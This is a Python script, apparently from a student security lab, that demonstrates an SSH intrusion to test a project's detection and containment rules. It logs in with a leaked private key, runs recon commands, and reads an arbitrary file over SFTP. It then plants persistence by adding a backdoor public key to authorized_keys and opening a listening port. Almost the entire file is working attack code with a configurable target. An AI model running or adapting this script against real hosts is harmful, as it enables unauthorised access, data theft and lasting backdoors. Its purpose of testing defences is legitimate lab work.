#!/usr/bin/env python3
"""Standalone SSH Leaked-Key & Backdoor Persistence Attack Script (Lab Proof-of-Concept).

Proves all new PBL4 SSH Guard defense rules in live demo:
  1. Banner Grabbing (TCP :22)
  2. Login with leaked Private Key (triggers SIEM Fingerprint + Non-Whitelist + Paramiko anomaly)
  3. Remote OS recon commands (`id`, `uname -a`, `cat /etc/hostname`) -> populates SIEM Forensic Command Log
  4. SFTP Exfiltration of sensitive file -> triggers SFTP_EXFIL alert
  5. Controlled Backdoor Persistence:
       - Injects tagged demo Public Key (`pbl4-demo-backdoor-key`) into ~/.ssh/authorized_keys
       - Opens localhost bind port (default 127.0.0.1:4444) during hold window
     -> Proves 4-point Backdoor Scanner detects BOTH `authorized_keys (+1)` and `listening_ports (+1)`!
  6. Holds session & monitors whether Target L2 / `KILL & CHẶN SSH` actively severs the connection!

Usage:
  .venv/bin/python attacker/scripts/ssh_backdoor_attack.py \\
    --target-ip 172.20.10.2 --user kaisrtia --key ~/.ssh/id_ed25519 --hold-sec 20

Cleanup only (remove demo backdoor key if left behind):
  .venv/bin/python attacker/scripts/ssh_backdoor_attack.py \\
    --target-ip 172.20.10.2 --user kaisrtia --key ~/.ssh/id_ed25519 --cleanup-only
"""
import argparse
import hashlib
import json
import os
from pathlib import Path
import socket
import sys
import time

DEMO_BACKDOOR_COMMENT = "pbl4-demo-backdoor-key"
DEMO_BACKDOOR_PUBKEY = (
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHBibDRkZW1vYmFja2Rvb3JrZXlwYmwxMjM0NTY3ODkw "
    + DEMO_BACKDOOR_COMMENT
)


def _connect_paramiko(host, port, user, key_file, password=None, timeout=4):
    try:
        import paramiko
    except ImportError as exc:
        raise RuntimeError("Thiếu paramiko — hãy chạy bằng .venv/bin/python") from exc
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    kwargs = dict(
        hostname=host,
        port=port,
        username=user,
        timeout=timeout,
        banner_timeout=timeout,
        auth_timeout=timeout,
        allow_agent=False,
        look_for_keys=False,
    )
    if password:
        kwargs["password"] = password
    else:
        kwargs["key_filename"] = str(Path(key_file).expanduser())
    client.connect(**kwargs)
    return client


def _exec_cmd(client, cmd, timeout=5):
    _, stdout, stderr = client.exec_command(cmd, timeout=timeout)
    out = stdout.read(8192).decode(errors="replace").strip()
    err = stderr.read(4096).decode(errors="replace").strip()
    code = stdout.channel.recv_exit_status()
    return code, out, err


def cleanup_backdoor_key(client):
    py = (
        "import os, pathlib\n"
        "p = pathlib.Path(os.path.expanduser('~/.ssh/authorized_keys'))\n"
        "if p.is_file():\n"
        f"    lines = [l for l in p.read_text(errors='replace').splitlines(keepends=True) if {DEMO_BACKDOOR_COMMENT!r} not in l]\n"
        "    p.write_text(''.join(lines), encoding='utf-8')\n"
        "    os.chmod(p, 0o600)\n"
        "print('CLEANED')\n"
    )
    code, out, err = _exec_cmd(client, f"python3 -c {json.dumps(py)}")
    return code == 0 and "CLEANED" in out, err


def run_attack(args):
    print(f"=== [PBL4 SSH BACKDOOR ATTACK] Target {args.user}@{args.target_ip}:{args.port} ===", flush=True)

    # Step 1: Banner Grabbing
    print("\n[1/5] Banner Grabbing (TCP :22)...", flush=True)
    try:
        with socket.create_connection((args.target_ip, args.port), timeout=3) as sock:
            sock.settimeout(3)
            banner = sock.recv(256).decode(errors="replace").strip()
        print(f"  ✓ Banner nhận được: {banner}", flush=True)
    except (TimeoutError, socket.timeout):
        print("  ✗ BỊ CHẶN Ở TẦNG MẠNG (TimeoutError — iptables DROP cổng 22 đang hoạt động!)", flush=True)
        return 2
    except ConnectionRefusedError:
        print("  ✗ BỊ TỪ CHỐI KẾT NỐI (ConnectionRefused — sshd tắt hoặc REJECT)", flush=True)
        return 2

    # Step 2: Connect with leaked Private Key
    print("\n[2/5] Đăng nhập bằng Private Key bị lộ...", flush=True)
    try:
        import paramiko
        client = _connect_paramiko(args.target_ip, args.port, args.user, args.key, args.password)
    except Exception as exc:
        if exc.__class__.__name__ == "AuthenticationException":
            print("  ✗ BỊ CHẶN Ở TẦNG OPENSSH (AuthenticationException — Key đã bị thu hồi hoặc Khiên L2 sshd_config.d chặn!)", flush=True)
            return 3
        print(f"  ✗ Lỗi kết nối SSH: {type(exc).__name__}: {exc}", flush=True)
        return 2

    try:
        if args.cleanup_only:
            ok, err = cleanup_backdoor_key(client)
            print("  ✓ Đã gỡ sạch key backdoor demo." if ok else f"  ✗ Lỗi dọn key: {err}", flush=True)
            return 0 if ok else 1

        # Step 3: Recon commands (feeds SIEM Forensic Command Timeline)
        print("\n[3/5] Chạy lệnh do thám OS (tạo dấu vết Forensic Timeline trên SIEM)...", flush=True)
        for cmd in ("id", "uname -a", "cat /etc/hostname"):
            code, out, _ = _exec_cmd(client, cmd)
            print(f"  $ {cmd} -> (exit {code}) {out[:120]}", flush=True)

        # Step 4: SFTP File Exfiltration
        print(f"\n[4/5] Trích xuất file qua SFTP ({args.target_file})...", flush=True)
        sftp = client.open_sftp()
        try:
            with sftp.open(args.target_file, "rb") as handle:
                data = handle.read(16384)
            sha = hashlib.sha256(data).hexdigest()
            print(f"  ✓ Đọc thành công {len(data)} bytes · SHA-256: {sha[:24]}…", flush=True)
        except OSError as exc:
            print(f"  ! Không đọc được {args.target_file}: {exc} (bỏ qua bước SFTP)", flush=True)
        finally:
            sftp.close()

        # Step 5: Plant Controlled Backdoors (authorized_keys + localhost TCP bind port)
        print(f"\n[5/5] Cài Backdoor demo (authorized_keys + bind 127.0.0.1:{args.backdoor_port})...", flush=True)
        plant_py = (
            "import os, pathlib\n"
            "p = pathlib.Path(os.path.expanduser('~/.ssh/authorized_keys'))\n"
            "p.parent.mkdir(mode=0o700, parents=True, exist_ok=True)\n"
            "cur = p.read_text(errors='replace') if p.is_file() else ''\n"
            f"if {DEMO_BACKDOOR_COMMENT!r} not in cur:\n"
            "    if cur and not cur.endswith('\\n'): cur += '\\n'\n"
            f"    p.write_text(cur + {DEMO_BACKDOOR_PUBKEY!r} + '\\n', encoding='utf-8')\n"
            "    os.chmod(p, 0o600)\n"
            "    print('PLANTED_NEW')\n"
            "else:\n"
            "    print('ALREADY_PRESENT')\n"
        )
        _, out, err = _exec_cmd(client, f"python3 -c {json.dumps(plant_py)}")
        print(f"  ✓ Backdoor #1 (authorized_keys): {out or err}", flush=True)

        bind_py = (
            "import socket, time\n"
            "s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)\n"
            f"s.bind(('127.0.0.1', {int(args.backdoor_port)})); s.listen(4); s.settimeout(0.25)\n"
            "print('LISTENING', flush=True)\n"
            f"end = time.monotonic() + {max(1, int(args.hold_sec))}\n"
            "while time.monotonic() < end:\n"
            "    try: c, _ = s.accept(); c.close()\n"
            "    except socket.timeout: continue\n"
            "s.close()\n"
        )
        _, bd_out, _ = client.exec_command(f"python3 -u -c {json.dumps(bind_py)}", timeout=3)
        bd_chan = bd_out.channel
        print(
            f"  ✓ Backdoor #2 (listening port): 127.0.0.1:{args.backdoor_port} đang mở trong {args.hold_sec}s",
            flush=True,
        )
        print(
            "\n>>> ĐANG GIỮ PHIÊN! Hãy mở tab [SSH GUARD] trên God-View để:\n"
            "    1) Xem phiên SSH + Fingerprint + danh sách lệnh Forensic Timeline\n"
            "    2) Bấm [QUÉT BACKDOOR] -> phải thấy đỏ authorized_keys (+1) & listening_ports (+1)\n"
            "    3) Bấm [KILL & CHẶN SSH] hoặc [THU HỒI KEY] để kiểm chứng đá phiên ngay lập tức!\n",
            flush=True,
        )

        # Monitor active session during hold_sec to detect real kill / containment!
        transport = client.get_transport()
        deadline = time.monotonic() + max(0, int(args.hold_sec))
        severed = False
        while time.monotonic() < deadline:
            if not transport or not transport.is_active():
                severed = True
                break
            try:
                transport.send_ignore()
            except Exception:
                severed = True
                break
            time.sleep(0.5)

        if severed:
            print("⚡ PHIÊN SSH ĐÃ BỊ NGẮT GIỮA CHỪNG TỪ PHÍA TARGET (PHÒNG THỦ / CONTAINMENT HOẠT ĐỘNG THẬT!)", flush=True)
            return 4

        bd_chan.close()
        if args.auto_cleanup:
            cleanup_backdoor_key(client)
            print("  ✓ Đã tự dọn key backdoor demo (--auto-cleanup).", flush=True)
        print("\n=== Hoàn tất phiên tấn công (không bị phòng thủ ngăn chặn) ===", flush=True)
        return 0
    finally:
        client.close()


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--target-ip", required=True, help="IPv4 của Máy 1 (Target Server)")
    parser.add_argument("--port", type=int, default=22)
    parser.add_argument("--user", default=os.environ.get("LAB_SSH_USER", "lab"))
    parser.add_argument("--key", default="~/.ssh/id_ed25519", help="Đường dẫn tới Private Key bị lộ")
    parser.add_argument("--password", default=None)
    parser.add_argument("--target-file", default="/etc/hostname", help="File mục tiêu đọc qua SFTP")
    parser.add_argument("--backdoor-port", type=int, default=4444)
    parser.add_argument("--hold-sec", type=int, default=15)
    parser.add_argument("--auto-cleanup", action="store_true", help="Tự gỡ key backdoor khi kết thúc")
    parser.add_argument("--cleanup-only", action="store_true", help="Chỉ gỡ key backdoor demo rồi thoát")
    args = parser.parse_args()
    return run_attack(args)


if __name__ == "__main__":
    sys.exit(main())
